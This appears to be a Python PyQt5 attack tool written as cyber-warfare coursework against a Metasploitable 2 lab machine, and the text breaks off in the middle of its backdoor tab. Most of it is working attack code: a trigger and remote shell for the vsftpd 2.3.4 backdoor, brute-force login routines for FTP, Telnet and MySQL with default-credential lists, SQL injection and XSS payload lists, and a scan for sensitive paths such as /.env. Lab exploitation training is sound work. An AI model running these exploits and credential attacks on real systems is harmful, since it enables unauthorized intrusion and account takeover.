#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║   SPECTRE  ·  Metasploitable Exploitation Framework         ║
║   Target: Metasploitable 2  ·  Pure Python (no root/scapy)  ║
║   John Bryce / ThinkCyber  ·  Cyber Warfare ZX310           ║
╚══════════════════════════════════════════════════════════════╝

IMPORTANT: Run as regular user — no sudo needed.
    python3 spectre.py
"""

import sys, socket, threading, time, requests, base64
from datetime import datetime
from PyQt5.QtWidgets import (
    QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
    QTabWidget, QLabel, QPushButton, QLineEdit, QTextEdit,
    QGridLayout, QSpinBox, QComboBox, QFrame, QProgressBar,
    QCheckBox, QSplitter
)
from PyQt5.QtCore import Qt, QThread, pyqtSignal, QObject
from PyQt5.QtGui import QFont, QPalette, QColor

requests.packages.urllib3.disable_warnings()

# ════════════════════════════════════════════════════════════════
#  THEME  —  Deep Crimson / Gold  (totally different from PHANTOM)
# ════════════════════════════════════════════════════════════════
C = {
    "bg0":     "#0c0608",
    "bg1":     "#130a0c",
    "bg2":     "#1a0d10",
    "bg3":     "#200f12",
    "input":   "#170a0d",
    "gold":    "#d4a017",
    "gold2":   "#f0c040",
    "red":     "#e53030",
    "crimson": "#8b0000",
    "green":   "#22c55e",
    "cyan":    "#06b6d4",
    "purple":  "#a855f7",
    "text1":   "#f5ddc8",
    "text2":   "#7a5a50",
    "border":  "#2a1218",
    "border2": "#3a1a20",
    "dim":     "#3d1f25",
}

QSS = """
QMainWindow, QWidget {
    background-color: %(bg0)s;
    color: %(text1)s;
    font-family: 'Consolas', 'Courier New', monospace;
    font-size: 12px;
}
QTabWidget::pane {
    border: 1px solid %(border2)s;
    background-color: %(bg1)s;
    border-radius: 10px;
    top: -1px;
}
QTabBar::tab {
    background: qlineargradient(x1:0,y1:0,x2:0,y2:1,
        stop:0 %(bg2)s, stop:1 %(bg1)s);
    color: %(text2)s;
    padding: 10px 18px;
    margin-right: 4px;
    border-radius: 8px 8px 0 0;
    font-size: 10px;
    font-weight: bold;
    letter-spacing: 2px;
    border: 1px solid %(border)s;
    border-bottom: none;
}
QTabBar::tab:selected {
    background: qlineargradient(x1:0,y1:0,x2:0,y2:1,
        stop:0 %(dim)s, stop:1 %(bg1)s);
    color: %(gold)s;
    border: 1px solid %(gold)s;
    border-bottom: none;
}
QTabBar::tab:hover:!selected {
    background-color: %(bg3)s;
    color: %(gold2)s;
}
QPushButton {
    background: qlineargradient(x1:0,y1:0,x2:1,y2:1,
        stop:0 %(crimson)s, stop:1 %(bg2)s);
    color: %(gold)s;
    border: 1px solid %(gold)s;
    border-radius: 8px;
    padding: 9px 22px;
    font-size: 10px;
    font-weight: bold;
    letter-spacing: 2.5px;
}
QPushButton:hover {
    background: qlineargradient(x1:0,y1:0,x2:1,y2:0,
        stop:0 %(gold)s, stop:1 %(gold2)s);
    color: %(bg0)s;
    border: 1px solid %(gold2)s;
}
QPushButton:pressed {
    background: %(crimson)s;
    color: %(gold2)s;
}
QPushButton#green {
    background: qlineargradient(x1:0,y1:0,x2:1,y2:1,
        stop:0 #052010, stop:1 %(bg2)s);
    color: %(green)s; border: 1px solid %(green)s;
}
QPushButton#green:hover {
    background: %(green)s; color: %(bg0)s;
}
QPushButton#red {
    background: qlineargradient(x1:0,y1:0,x2:1,y2:1,
        stop:0 %(crimson)s, stop:1 %(bg2)s);
    color: %(red)s; border: 1px solid %(red)s;
}
QPushButton#red:hover {
    background: %(red)s; color: #fff;
}
QPushButton#cyan {
    background: qlineargradient(x1:0,y1:0,x2:1,y2:1,
        stop:0 #051520, stop:1 %(bg2)s);
    color: %(cyan)s; border: 1px solid %(cyan)s;
}
QPushButton#cyan:hover {
    background: %(cyan)s; color: %(bg0)s;
}
QLineEdit, QSpinBox, QComboBox {
    background-color: %(input)s;
    color: %(text1)s;
    border: 1px solid %(border2)s;
    border-radius: 6px;
    padding: 8px 12px;
    font-size: 12px;
    selection-background-color: %(crimson)s;
}
QLineEdit:focus, QSpinBox:focus, QComboBox:focus {
    border: 1px solid %(gold)s;
    background-color: %(bg2)s;
}
QSpinBox::up-button, QSpinBox::down-button {
    background: %(border2)s; border-radius: 3px; width: 18px;
}
QComboBox::drop-down { border: none; width: 24px; }
QComboBox QAbstractItemView {
    background: %(bg2)s; color: %(text1)s;
    selection-background-color: %(crimson)s;
    border: 1px solid %(border2)s;
}
QTextEdit {
    background-color: #050205;
    color: #d4a017;
    border: 1px solid %(border2)s;
    border-radius: 8px;
    padding: 10px;
    font-size: 12px;
    font-family: 'Consolas', 'Courier New', monospace;
}
QTextEdit:focus { border: 1px solid %(gold)s; }
QProgressBar {
    background: %(input)s;
    border: 1px solid %(border2)s;
    border-radius: 5px;
    text-align: center;
    color: %(text1)s;
    font-size: 10px;
}
QProgressBar::chunk {
    background: qlineargradient(x1:0,y1:0,x2:1,y2:0,
        stop:0 %(crimson)s, stop:1 %(gold)s);
    border-radius: 4px;
}
QScrollBar:vertical {
    background: %(bg1)s; width: 7px; border-radius: 3px;
}
QScrollBar::handle:vertical {
    background: %(border2)s; border-radius: 3px; min-height: 20px;
}
QScrollBar::handle:vertical:hover { background: %(gold)s; }
QScrollBar::add-line:vertical, QScrollBar::sub-line:vertical { height: 0; }
QCheckBox { color: %(text2)s; font-size: 11px; spacing: 8px; }
QCheckBox::indicator {
    width: 14px; height: 14px;
    border: 1px solid %(border2)s;
    border-radius: 3px; background: %(input)s;
}
QCheckBox::indicator:checked {
    background: %(gold)s; border: 1px solid %(gold2)s;
}
QSplitter::handle { background: %(border2)s; }
""" % C


# ════════════════════════════════════════════════════════════════
#  HELPERS
# ════════════════════════════════════════════════════════════════
def ts(): return datetime.now().strftime("%H:%M:%S")

def hdr(text):
    l = QLabel(text)
    l.setStyleSheet(
        f"color:{C['gold']};font-size:9px;font-weight:bold;"
        f"letter-spacing:3px;padding:4px 0 3px 2px;"
        f"border-bottom:1px solid {C['border2']};margin-bottom:6px;"
    )
    return l

def flabel(text):
    l = QLabel(text)
    l.setStyleSheet(f"color:{C['text2']};font-size:10px;font-weight:bold;letter-spacing:1px;")
    return l


class Terminal(QTextEdit):
    """Thread-safe terminal — update only via log_signal."""
    log_signal = pyqtSignal(str, str)   # message, color

    def __init__(self, h=None):
        super().__init__()
        self.setReadOnly(True)
        if h: self.setFixedHeight(h)
        self.log_signal.connect(self._append)

    def _append(self, msg, color):
        self.append(f'<span style="color:{color}">[{ts()}] {msg}</span>')

    # ── safe callers (can be called from ANY thread) ──
    def log(self, m, c=None):   self.log_signal.emit(m, c or C["gold"])
    def ok(self, m):             self.log_signal.emit(m, C["green"])
    def err(self, m):            self.log_signal.emit(m, C["red"])
    def info(self, m):           self.log_signal.emit(m, C["cyan"])
    def dim(self, m):            self.log_signal.emit(m, C["text2"])
    def warn(self, m):           self.log_signal.emit(m, "#f97316")


# ════════════════════════════════════════════════════════════════
#  TAB 1 — SERVICE RECON
#  Pure socket banner grab + port check — no root, no scapy
# ════════════════════════════════════════════════════════════════
META_PORTS = [
    21,22,23,25,53,80,111,139,143,445,512,513,514,
    1099,1524,2049,2121,3306,3632,5432,5900,6000,6667,8009,8180
]

class ReconTab(QWidget):
    def __init__(self):
        super().__init__()
        lay = QVBoxLayout(self); lay.setSpacing(10); lay.setContentsMargins(18,16,18,12)
        lay.addWidget(hdr("▸  SERVICE  RECON  —  pure  socket  banner  grab"))

        cfg = QHBoxLayout()
        cfg.addWidget(flabel("TARGET:"))
        self.ip = QLineEdit("192.168.108.157"); cfg.addWidget(self.ip)
        cfg.addWidget(flabel("TIMEOUT (s):"))
        self.tout = QSpinBox(); self.tout.setRange(1,10); self.tout.setValue(2)
        cfg.addWidget(self.tout); cfg.addStretch()
        lay.addLayout(cfg)

        btn = QHBoxLayout()
        self.scan_btn = QPushButton("⚡  RECON  TARGET"); self.scan_btn.clicked.connect(self._run)
        btn.addWidget(self.scan_btn)
        self.stat = QLabel(""); self.stat.setStyleSheet(f"color:{C['gold']};font-size:11px;margin-left:12px;")
        btn.addWidget(self.stat); btn.addStretch()
        lay.addLayout(btn)

        self.prog = QProgressBar(); lay.addWidget(self.prog)
        lay.addWidget(hdr("▸  RESULTS"))
        self.out = Terminal(); lay.addWidget(self.out)

    def _run(self):
        ip = self.ip.text().strip()
        self.out.clear(); self.prog.setValue(0)
        self.out.info(f"Recon on {ip} — checking {len(META_PORTS)} Metasploitable ports...")
        self._worker = _ReconWorker(ip, META_PORTS, self.tout.value(), self.out, self.prog, self.stat)
        self._worker.start()


class _ReconWorker(QThread):
    def __init__(self, ip, ports, tout, out, prog, stat):
        super().__init__()
        self.ip=ip; self.ports=ports; self.tout=tout
        self.out=out; self.prog=prog; self.stat=stat
        self._open=0

    def _grab(self, port):
        svc = {21:"FTP",22:"SSH",23:"TELNET",25:"SMTP",53:"DNS",
               80:"HTTP",111:"RPCBIND",139:"NETBIOS",143:"IMAP",
               445:"SMB",512:"REXEC",513:"RLOGIN",514:"RSH",
               1099:"JAVA-RMI",1524:"BINDSHELL",2049:"NFS",
               2121:"FTP-ALT",3306:"MYSQL",3632:"DISTCC",
               5432:"POSTGRESQL",5900:"VNC",6000:"X11",
               6667:"IRC",8009:"AJP13",8180:"TOMCAT"}.get(port,"")
        try:
            s = socket.socket(); s.settimeout(self.tout)
            if s.connect_ex((self.ip, port)) != 0:
                s.close(); return None, None, None
            banner = ""
            for probe in [b"HEAD / HTTP/1.0\r\n\r\n", b"EHLO x\r\n", b"\r\n"]:
                try:
                    s.send(probe); raw = s.recv(256)
                    if raw.strip():
                        banner = raw.decode(errors="replace").split("\r\n")[0][:80]
                        break
                except: continue
            s.close()
            self._open += 1
            return port, svc, banner
        except: return None, None, None

    def run(self):
        results = []
        for i, port in enumerate(self.ports):
            p, svc, banner = self._grab(port)
            self.prog.setValue(int((i+1)/len(self.ports)*100))
            if p:
                self.out.ok(f"  {p:<6}  {svc:<12}  {banner}")
                results.append((p, svc, banner))
        self.out.info(f"Recon complete — {self._open} open ports")
        self.stat.setText(f"{self._open} open")

        # ─ vuln hints ─
        open_ports = [r[0] for r in results]
        self.out.warn("─── Vulnerability Hints ───────────────────────")
        hints = {
            21:  "vsftpd 2.3.4  →  BACKDOOR  (use FTP Backdoor tab)",
            22:  "OpenSSH 4.7p1  →  try brute force (use Brute Force tab)",
            23:  "Telnet  →  cleartext credentials (use Brute Force tab)",
            1524:"Bindshell  →  DIRECT ROOT SHELL (use Backdoor tab!)",
            6667:"UnrealIRCd  →  BACKDOOR via AB; prefix (use Backdoor tab)",
            3306:"MySQL  →  try root:root / root:'' (use Brute Force tab)",
            5432:"PostgreSQL  →  try postgres:postgres",
            5900:"VNC  →  try empty password",
            8180:"Apache Tomcat  →  default admin:admin",
        }
        for port, hint in hints.items():
            if port in open_ports:
                self.out.warn(f"  [{port}]  {hint}")


# ════════════════════════════════════════════════════════════════
#  TAB 2 — FTP BACKDOOR  (vsftpd 2.3.4)
#  Sends ":)" in username → triggers backdoor shell on port 6200
# ════════════════════════════════════════════════════════════════
class FTPBackdoorTab(QWidget):
    def __init__(self):
        super().__init__()
        lay = QVBoxLayout(self); lay.setSpacing(10); lay.setContentsMargins(18,16,18,12)
        lay.addWidget(hdr("▸  vsftpd  2.3.4  BACKDOOR  EXPLOIT  —  CVE-2011-2523"))

        # ─ Explanation ─
        info = QLabel(
            "  HOW IT WORKS:  vsftpd 2.3.4 has a hardcoded backdoor.\n"
            "  Sending username with ':)' triggers a root shell on port 6200.\n"
            "  Step 1: Trigger the backdoor via FTP port 21.\n"
            "  Step 2: Connect to the backdoor shell on port 6200.\n"
            "  Step 3: Run commands on the remote root shell."
        )
        info.setWordWrap(True)
        info.setStyleSheet(
            f"background:{C['bg2']};color:{C['gold']};font-size:11px;"
            f"padding:12px;border:1px solid {C['border2']};border-radius:8px;"
            f"border-left:3px solid {C['gold']};"
        )
        lay.addWidget(info)

        cfg = QHBoxLayout()
        cfg.addWidget(flabel("TARGET:")); self.ip = QLineEdit("192.168.108.157"); cfg.addWidget(self.ip)
        cfg.addWidget(flabel("FTP PORT:")); self.ftp_port = QSpinBox(); self.ftp_port.setRange(1,65535); self.ftp_port.setValue(21); cfg.addWidget(self.ftp_port)
        cfg.addWidget(flabel("BACKDOOR PORT:")); self.bd_port = QSpinBox(); self.bd_port.setRange(1,65535); self.bd_port.setValue(6200); cfg.addWidget(self.bd_port)
        cfg.addStretch(); lay.addLayout(cfg)

        btn = QHBoxLayout()
        trig = QPushButton("💀  TRIGGER  BACKDOOR"); trig.clicked.connect(self._trigger); btn.addWidget(trig)
        conn = QPushButton("🔗  CONNECT  SHELL"); conn.setObjectName("green"); conn.clicked.connect(self._connect_shell); btn.addWidget(conn)
        btn.addStretch(); lay.addLayout(btn)

        lay.addWidget(hdr("▸  SHELL  COMMAND"))
        cmd_row = QHBoxLayout()
        cmd_row.addWidget(flabel("CMD:"))
        self.cmd_in = QLineEdit("id"); self.cmd_in.setPlaceholderText("Command to run on backdoor shell (e.g. id, whoami, uname -a, cat /etc/passwd)")
        cmd_row.addWidget(self.cmd_in)
        run_btn = QPushButton("▶  RUN"); run_btn.setObjectName("cyan"); run_btn.clicked.connect(self._run_cmd)
        cmd_row.addWidget(run_btn); lay.addLayout(cmd_row)

        lay.addWidget(hdr("▸  OUTPUT"))
        self.out = Terminal(); lay.addWidget(self.out)
        self._shell_sock = None

    def _trigger(self):
        ip = self.ip.text().strip()
        self.out.clear()
        self.out.info(f"Triggering vsftpd 2.3.4 backdoor on {ip}:21...")
        def worker():
            try:
                s = socket.socket(); s.settimeout(5)
                s.connect((ip, self.ftp_port.value()))
                banner = s.recv(256).decode(errors="replace").strip()
                self.out.info(f"FTP Banner: {banner}")
                if "2.3.4" in banner:
                    self.out.warn("✓ Confirmed vsftpd 2.3.4 — vulnerable!")
                s.send(b"USER backdooruser:)\r\n"); time.sleep(0.3)
                s.send(b"PASS anypassword\r\n");    time.sleep(1)
                try: resp = s.recv(256).decode(errors="replace"); self.out.dim(f"FTP Response: {resp.strip()}")
                except: pass
                s.close()
                self.out.ok("Backdoor trigger sent — now click CONNECT SHELL")
            except Exception as e:
                self.out.err(f"Error: {e}")
        threading.Thread(target=worker, daemon=True).start()

    def _connect_shell(self):
        ip = self.ip.text().strip()
        port = self.bd_port.value()
        self.out.info(f"Connecting to backdoor shell {ip}:{port}...")
        def worker():
            try:
                self._shell_sock = socket.socket(); self._shell_sock.settimeout(5)
                self._shell_sock.connect((ip, port))
                self.out.ok(f"✓ Connected to backdoor shell on {ip}:{port}")
                self.out.warn("Shell active — type commands in CMD field and click RUN")
                try:
                    banner = self._shell_sock.recv(256).decode(errors="replace")
                    if banner.strip(): self.out.info(f"Shell: {banner.strip()}")
                except: pass
            except Exception as e:
                self.out.err(f"Could not connect: {e}")
                self.out.warn("Make sure you triggered the backdoor first!")
                self._shell_sock = None
        threading.Thread(target=worker, daemon=True).start()

    def _run_cmd(self):
        cmd = self.cmd_in.text().strip()
        if not self._shell_sock:
            self.out.err("Not connected — trigger backdoor then connect shell first!"); return
        def worker():
            try:
                self._shell_sock.settimeout(4)
                self._shell_sock.send((cmd + "\n").encode())
                time.sleep(0.5)
                out = b""
                while True:
                    try: chunk = self._shell_sock.recv(4096); out += chunk
                    except: break
                    if len(chunk) < 4096: break
                result = out.decode(errors="replace").strip()
                self.out.ok(f"$ {cmd}")
                for line in result.splitlines(): self.out.log(f"  {line}", C["text1"])
            except Exception as e:
                self.out.err(f"Shell error: {e}"); self._shell_sock = None
        threading.Thread(target=worker, daemon=True).start()


# ════════════════════════════════════════════════════════════════
#  TAB 3 — BRUTE FORCE (FTP / Telnet / MySQL)
# ════════════════════════════════════════════════════════════════
DEFAULT_USERS = ["root","admin","msfadmin","user","test","guest","postgres","ftp","anonymous"]
DEFAULT_PASS  = ["root","toor","admin","password","123456","msfadmin","","user","test","guest","postgres","letmein","qwerty"]

class BruteTab(QWidget):
    def __init__(self):
        super().__init__()
        self._stop = False
        lay = QVBoxLayout(self); lay.setSpacing(10); lay.setContentsMargins(18,16,18,12)
        lay.addWidget(hdr("▸  CREDENTIAL  BRUTE  FORCE  —  FTP  /  TELNET  /  MYSQL"))

        cfg = QGridLayout(); cfg.setSpacing(10); cfg.setColumnStretch(1,2); cfg.setColumnStretch(3,2)
        cfg.addWidget(flabel("TARGET"), 0, 0)
        self.ip = QLineEdit("192.168.108.157"); cfg.addWidget(self.ip, 0, 1)
        cfg.addWidget(flabel("SERVICE"), 0, 2)
        self.svc = QComboBox(); self.svc.addItems(["FTP (21)","Telnet (23)","MySQL (3306)","PostgreSQL (5432)","VNC (5900)"])
        self.svc.currentTextChanged.connect(self._update_port); cfg.addWidget(self.svc, 0, 3)
        cfg.addWidget(flabel("PORT"), 1, 0)
        self.port = QSpinBox(); self.port.setRange(1,65535); self.port.setValue(21); cfg.addWidget(self.port, 1, 1)
        cfg.addWidget(flabel("DELAY (ms)"), 1, 2)
        self.delay = QSpinBox(); self.delay.setRange(0,2000); self.delay.setValue(100); cfg.addWidget(self.delay, 1, 3)
        lay.addLayout(cfg)

        # ─ Wordlists ─
        lists = QHBoxLayout()
        for attr, label, default in [("ubox","USERNAMES","\n".join(DEFAULT_USERS)),
                                      ("pbox","PASSWORDS","\n".join(DEFAULT_PASS))]:
            col = QVBoxLayout()
            col.addWidget(flabel(label))
            box = QTextEdit(); box.setPlainText(default); box.setFixedHeight(110)
            box.setStyleSheet(f"background:{C['bg2']};color:{C['gold']};border:1px solid {C['border2']};border-radius:6px;padding:6px;font-size:11px;")
            col.addLayout(self._make_box_layout(box))
            col.addWidget(box)
            setattr(self, attr, box)
            lists.addLayout(col)
        lay.addLayout(lists)

        btn = QHBoxLayout()
        self.atk_btn = QPushButton("💀  START  ATTACK"); self.atk_btn.clicked.connect(self._start); btn.addWidget(self.atk_btn)
        stop_btn = QPushButton("■  STOP"); stop_btn.setObjectName("red"); stop_btn.clicked.connect(lambda: setattr(self, "_stop", True)); btn.addWidget(stop_btn)
        btn.addStretch()
        self.stat = QLabel(""); self.stat.setStyleSheet(f"color:{C['gold']};font-size:11px;margin-left:12px;")
        btn.addWidget(self.stat); lay.addLayout(btn)

        self.prog = QProgressBar(); lay.addWidget(self.prog)
        lay.addWidget(hdr("▸  OUTPUT"))
        self.out = Terminal(); lay.addWidget(self.out)

    def _make_box_layout(self, box):
        """Makes a small preset row above each textbox."""
        return QHBoxLayout()

    def _update_port(self, txt):
        p = {"FTP (21)":21,"Telnet (23)":23,"MySQL (3306)":3306,"PostgreSQL (5432)":5432,"VNC (5900)":5900}
        self.port.setValue(p.get(txt, 21))

    def _try_ftp(self, ip, port, user, pwd):
        try:
            s = socket.socket(); s.settimeout(4)
            s.connect((ip, port))
            s.recv(256)
            s.send(f"USER {user}\r\n".encode()); time.sleep(0.1); s.recv(256)
            s.send(f"PASS {pwd}\r\n".encode());  time.sleep(0.2)
            r = s.recv(256).decode(errors="replace")
            s.close()
            return "230" in r  # 230 = Login successful
        except: return False

    def _try_telnet(self, ip, port, user, pwd):
        try:
            s = socket.socket(); s.settimeout(5)
            s.connect((ip, port))
            time.sleep(0.3)
            buf = b""
            for _ in range(10):
                try: buf += s.recv(512)
                except: break
                if b"login:" in buf.lower(): break
                time.sleep(0.2)
            s.send((user + "\n").encode()); time.sleep(0.5)
            buf2 = b""
            for _ in range(5):
                try: buf2 += s.recv(512)
                except: break
                if b"password:" in buf2.lower(): break
                time.sleep(0.3)
            s.send((pwd + "\n").encode()); time.sleep(1)
            resp = b""
            for _ in range(5):
                try: resp += s.recv(512)
                except: break
                time.sleep(0.3)
            s.close()
            resp_txt = resp.decode(errors="replace").lower()
            return "$" in resp_txt or "#" in resp_txt or "last login" in resp_txt
        except: return False

    def _try_mysql(self, ip, port, user, pwd):
        try:
            s = socket.socket(); s.settimeout(4)
            s.connect((ip, port))
            data = s.recv(1024)
            if not data: s.close(); return False
            # MySQL handshake — check for greeting
            if b"mysql" in data.lower() or len(data) > 4:
                # Build simple auth packet (just check if we get auth error or success)
                # Simple heuristic: MySQL returns 0x00 on success
                pkt_len = len(user) + len(pwd) + 32
                auth = bytearray(4)
                auth[0] = pkt_len & 0xff
                auth += (0).to_bytes(4,"little")  # capabilities
                auth += (1).to_bytes(4,"little")  # max packet
                auth += b'\x21'                    # charset utf8
                auth += b'\x00' * 23               # reserved
                auth += user.encode() + b'\x00'
                if pwd:
                    auth += len(pwd).to_bytes(1,"little") + pwd.encode()
                else:
                    auth += b'\x00'
                s.send(bytes(auth))
                resp = s.recv(256)
                s.close()
                return resp and resp[0] != 0xff  # 0xff = error
            s.close(); return False
        except: return False

    def _start(self):
        self._stop = False
        ip     = self.ip.text().strip()
        port   = self.port.value()
        svc    = self.svc.currentText()
        users  = [u.strip() for u in self.ubox.toPlainText().splitlines() if u.strip()]
        pwds   = [p.strip() for p in self.pbox.toPlainText().splitlines() if p.strip()]
        total  = len(users) * len(pwds)
        delay  = self.delay.value() / 1000.0

        self.out.clear(); self.prog.setValue(0)
        self.out.info(f"Brute forcing {svc} on {ip}:{port}")
        self.out.info(f"Users: {len(users)}  Passwords: {len(pwds)}  Total: {total:,} attempts")

        def worker():
            tried = 0
            for user in users:
                for pwd in pwds:
                    if self._stop:
                        self.out.warn("Stopped by user."); return
                    if svc.startswith("FTP"):
                        success = self._try_ftp(ip, port, user, pwd)
                    elif svc.startswith("Telnet"):
                        success = self._try_telnet(ip, port, user, pwd)
                    elif svc.startswith("MySQL"):
                        success = self._try_mysql(ip, port, user, pwd)
                    else:
                        success = False

                    tried += 1
                    self.prog.setValue(int(tried/total*100))
                    self.stat.setText(f"{tried}/{total}")

                    if success:
                        self.out.ok(f"  ✓✓✓  VALID  →  {user}:{pwd}")
                    else:
                        self.out.dim(f"  [ ] {user}:{pwd}")
                    if delay: time.sleep(delay)
            self.out.info(f"Attack complete — {tried} attempts")
            self.prog.setValue(100)

        threading.Thread(target=worker, daemon=True).start()


# ════════════════════════════════════════════════════════════════
#  TAB 4 — WEB ATTACK (DVWA on Metasploitable)
# ════════════════════════════════════════════════════════════════
SQLI_PAYLOADS = [
    "' OR '1'='1",
    "' OR '1'='1'--",
    "' OR 1=1--",
    "\" OR \"\"=\"",
    "' OR 1=1#",
    "admin'--",
    "' OR 'x'='x",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' UNION SELECT NULL--",
    "1' UNION SELECT NULL,NULL--",
    "1' UNION SELECT user(),version()--",
    "' AND SLEEP(3)--",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
    "'><script>alert(document.cookie)</script>",
    "<body onload=alert('XSS')>",
]

COMMON_PATHS = [
    "/","/dvwa","/mutillidae","/phpMyAdmin","/tikiwiki",
    "/twiki","/test","/phpinfo.php","/.htaccess","/.git/config",
    "/.env","/config.php","/wp-admin","/admin","/login",
    "/manager/html","/server-status","/info.php","/robots.txt",
    "/backup.zip","/backup.tar.gz","/db.sql",
]

class WebAttackTab(QWidget):
    def __init__(self):
        super().__init__()
        lay = QVBoxLayout(self); lay.setSpacing(10); lay.setContentsMargins(18,16,18,12)
        lay.addWidget(hdr("▸  WEB  ATTACK  —  DVWA  /  Metasploitable  HTTP"))

        cfg = QHBoxLayout()
        cfg.addWidget(flabel("TARGET URL:"))
        self.url = QLineEdit("http://192.168.108.157"); cfg.addWidget(self.url)
        cfg.addStretch(); lay.addLayout(cfg)

        # ─ Attack buttons ─
        atk_row = QHBoxLayout()
        for lbl, fn, obj in [
            ("🔍  DIR  SCAN",    self._dir_scan,  None),
            ("💉  SQLI  PROBE",  self._sqli,      None),
            ("🔴  XSS  PROBE",   self._xss,       None),
            ("🔑  DVWA  LOGIN",  self._dvwa_login, "green"),
            ("📋  HTTP  HEADERS",self._headers,    "cyan"),
        ]:
            b = QPushButton(lbl)
            if obj: b.setObjectName(obj)
            b.clicked.connect(fn); atk_row.addWidget(b)
        atk_row.addStretch(); lay.addLayout(atk_row)

        # ─ DVWA Login ─
        dvwa_row = QHBoxLayout()
        dvwa_row.addWidget(flabel("DVWA USER:")); self.duser = QLineEdit("admin"); dvwa_row.addWidget(self.duser)
        dvwa_row.addWidget(flabel("PASS:"));      self.dpass = QLineEdit("password"); dvwa_row.addWidget(self.dpass)
        dvwa_row.addWidget(flabel("PATH:"));      self.dpath = QLineEdit("/dvwa/login.php"); dvwa_row.addWidget(self.dpath)
        dvwa_row.addStretch(); lay.addLayout(dvwa_row)

        lay.addWidget(hdr("▸  OUTPUT"))
        self.out = Terminal(); lay.addWidget(self.out)

    def _headers(self):
        url = self.url.text().strip()
        self.out.info(f"HTTP Headers: {url}")
        def w():
            try:
                r = requests.get(url, timeout=6, verify=False)
                self.out.ok(f"  Status: {r.status_code}  ({len(r.content)} bytes)")
                self.out.info(f"  Server: {r.headers.get('Server','?')}")
                self.out.info(f"  X-Powered-By: {r.headers.get('X-Powered-By','not set')}")
                sec = ["X-Frame-Options","Content-Security-Policy","X-XSS-Protection",
                       "Strict-Transport-Security","X-Content-Type-Options"]
                for h in sec:
                    if h in r.headers: self.out.ok(f"  [✓] {h}: {r.headers[h]}")
                    else:              self.out.warn(f"  [!] MISSING: {h}")
            except Exception as e: self.out.err(str(e))
        threading.Thread(target=w, daemon=True).start()

    def _dir_scan(self):
        base = self.url.text().strip().rstrip("/")
        self.out.info(f"Directory scan: {base}")
        def w():
            for path in COMMON_PATHS:
                try:
                    r = requests.get(base+path, timeout=4, verify=False, allow_redirects=False)
                    c = r.status_code
                    if c in (200,301,302,403):
                        self.out.ok(f"  [{c}]  {path}")
                    else:
                        self.out.dim(f"  [{c}]  {path}")
                except: pass
            self.out.info("Dir scan complete")
        threading.Thread(target=w, daemon=True).start()

    def _sqli(self):
        base = self.url.text().strip().rstrip("/")
        self.out.info(f"SQLi probe: {base}/dvwa/vulnerabilities/sqli/")
        def w():
            for p in SQLI_PAYLOADS:
                try:
                    url = f"{base}/dvwa/vulnerabilities/sqli/?id={requests.utils.quote(p)}&Submit=Submit"
                    r = requests.get(url, timeout=5, verify=False,
                                     cookies={"security":"low","PHPSESSID":"abc"})
                    if any(kw in r.text.lower() for kw in ["error","sql","syntax","mysql","ora-","warning"]):
                        self.out.ok(f"  [!!] SQL error reflected → {p}")
                    elif any(kw in r.text for kw in ["First name","Surname","admin"]):
                        self.out.ok(f"  [✓] Data returned → {p}")
                    else:
                        self.out.dim(f"  [ ] {p}")
                except Exception as e: self.out.err(str(e))
            self.out.info("SQLi probe complete")
        threading.Thread(target=w, daemon=True).start()

    def _xss(self):
        base = self.url.text().strip().rstrip("/")
        self.out.info(f"XSS probe: {base}/dvwa/vulnerabilities/xss_r/")
        def w():
            for p in XSS_PAYLOADS:
                try:
                    url = f"{base}/dvwa/vulnerabilities/xss_r/?name={requests.utils.quote(p)}"
                    r = requests.get(url, timeout=5, verify=False,
                                     cookies={"security":"low","PHPSESSID":"abc"})
                    if p in r.text:
                        self.out.ok(f"  [!!] XSS reflected! → {p}")
                    else:
                        self.out.dim(f"  [ ] filtered: {p}")
                except Exception as e: self.out.err(str(e))
            self.out.info("XSS probe complete")
        threading.Thread(target=w, daemon=True).start()

    def _dvwa_login(self):
        base = self.url.text().strip().rstrip("/")
        user = self.duser.text().strip()
        pwd  = self.dpass.text().strip()
        url  = base + self.dpath.text().strip()
        self.out.info(f"DVWA Login attempt: {user}:{pwd} → {url}")
        def w():
            try:
                sess = requests.Session()
                r1 = sess.get(url, timeout=6, verify=False)
                token = ""
                if "user_token" in r1.text:
                    import re
                    m = re.search(r"user_token.*?value='([^']+)'", r1.text)
                    if m: token = m.group(1)
                data = {"username":user,"password":pwd,"Login":"Login","user_token":token}
                r2 = sess.post(url, data=data, timeout=6, verify=False)
                if "logout" in r2.text.lower() or "welcome" in r2.text.lower():
                    self.out.ok(f"  ✓ Login SUCCESS → {user}:{pwd}")
                    self.out.ok(f"  PHPSESSID: {sess.cookies.get('PHPSESSID','?')}")
                else:
                    self.out.warn(f"  Login failed: {user}:{pwd}")
            except Exception as e: self.out.err(str(e))
        threading.Thread(target=w, daemon=True).start()


# ════════════════════════════════════════════════════════════════
#  TAB 5 — BACKDOOR CONNECT (port 1524 bindshell + IRC)
# ════════════════════════════════════════════════════════════════
class BackdoorTab(QWidget):
    def __init__(self):
        super().__init__()
        lay = QVBoxLayout(self); lay.setSpacing(10); lay.setContentsMargins(18,16,18,12)
        lay.addWidget(hdr("▸  BACKDOOR  CONNECT  —  Metasploitable  known  backdoors"))

        info = QLabel(
            "  Metasploitable 2 ships with pre-installed backdoors:\n\n"
            "  Port 1524  — Bindshell (instant root shell, no auth needed)\n"
            "  Port 6200  — vsftpd 2.3.4 (trigger via FTP Backdoor tab first)\n"
            "  Port 6667  — UnrealIRCd (send 'AB;COMMAND' to exec as root)"
        )
        info.setWordWrap(True)
        info.setStyleSheet(
            f"background:{C['bg2']};color:{C['gold']};font-size:11px;"
            f"padding:12px;border:1px solid {C['border2']};border-radius:8px;"
            f"border-left:3px solid {C['red']};"
        )
        lay.addWidget(info)

        cfg = QHBoxLayout()
        cfg.addWidget(flabel("TARGET:")); self.ip = QLineEdit("192.168.108.157"); cfg.addWidget(self.ip)
        cfg.addWidget(flabel("PORT:")); self.port = QSpinBox(); self.port.setRange(1,65535); self.port.setValue(1524); cfg.addWidget(self.port)
        cfg.addStretch(); lay.addLayout(cfg)

        btn = QHBoxLayout()
        for lbl, p, obj in [("💀  BINDSHELL (1524)",1524,None),
                             ("🐍  vsftpd (6200)",   6200,"cyan"),
                             ("📡  IRC BACKDOOR (6667)",6667,"cyan")]:
            b = QPushButton(lbl)
